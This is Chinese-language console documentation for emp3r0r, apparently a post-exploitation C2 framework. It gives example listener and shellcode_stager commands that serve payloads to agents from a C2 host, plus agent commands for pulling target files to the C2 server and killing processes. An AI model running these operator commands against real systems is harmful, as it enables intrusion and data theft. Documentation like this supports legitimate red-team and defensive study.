# 控制台接口

emp3r0r 控制台是一个基于 [Cobra](https://github.com/spf13/cobra) 和 [Reeflective Console](https://github.com/reeflective/console) 的强大命令行界面。它提供 Tab 补全、历史记录和结构化的命令层级。

## 导航和帮助

- **Tab 补全**：按 `TAB` 键自动补全命令、文件路径和选项。
- **帮助**：输入 `help` 或 `?` 查看可用命令。输入 `help <command>` 查看特定命令的用法。
- **退出**：输入 `exit`、`quit` 或 `q` 离开控制台。

## 核心命令

| 命令                  | 描述                                                                |
| :-------------------- | :------------------------------------------------------------------ |
| `ls_targets`          | 列出所有连接的 agent。                                              |
| `target <id/tag>`     | 选择一个活动的 agent 进行交互。                                     |
| `ls_modules`          | 列出所有可用模块。                                                  |
| `<module_name>`       | 直接作为根命令运行模块，并使用其标志。                              |
| `search <keyword>`    | 按关键字搜索模块。                                                  |
| `generate`            | 生成新的 agent 二进制文件。使用 `--type`, `--arch`, `--cc` 等标志。 |
| `debug --level <0-3>` | 设置调试日志级别。                                                  |

## 模块命令

模块命令是字面根命令。使用 `TAB` 可以补全模块名和标志。

示例：

```bash
listener --action start --stager /tmp/agent --loader /tmp/loader.bin --port 8080 --key my_secret_key --type http
shellcode_stager --DOWNLOAD_HOST <c2-ip> --DOWNLOAD_PORT 8080 --DOWNLOAD_PATH / --DOWNLOAD_KEY my_secret_key --MODULE_PATH "" --DOWNLOADER_MODULE_PATH "" --LISTENER_TYPE HTTP
```

对任何模块命令使用 `--help` 可查看标志和说明。

## 文件系统命令

这些命令在 **选定的 agent** 的文件系统上操作。

| 命令                               | 描述                            |
| :--------------------------------- | :------------------------------ |
| `ls [dir]`                         | 列出目录内容。                  |
| `cd <dir>`                         | 更改工作目录。                  |
| `pwd`                              | 打印工作目录。                  |
| `cat <file>`                       | 显示文件内容。                  |
| `rm <file>`                        | 删除文件或目录。                |
| `mkdir <dir>`                      | 创建目录。                      |
| `cp <src> <dst>`                   | 在远程系统上复制文件。          |
| `mv <src> <dst>`                   | 在远程系统上移动/重命名文件。   |
| `get --path <remote_path>`         | 从 agent 下载文件到 C2 服务器。 |
| `put --src <local_file> --dst mem:///<remote_name>` | 从 C2 服务器上传文件到 agent。  |

## 网络命令

| 命令         | 描述                            |
| :----------- | :------------------------------ |
| `net_helper` | 显示 agent 上的网络接口和路由。 |

## 系统命令

| 命令         | 描述                     |
| :----------- | :----------------------- |
| `ps`         | 列出正在运行的进程。     |
| `kill <pid>` | 终止进程。               |
| `suicide`    | 从目标系统中移除 agent。 |

## 提示

- **上下文感知**：提示符会更改以反映选定的 agent 和当前工作目录。
- **历史记录**：使用上/下箭头导航命令历史记录。
- **快捷方式**：许多命令都有别名（例如，`ls_targets` 可能有更短的别名，请查看 `help`）。
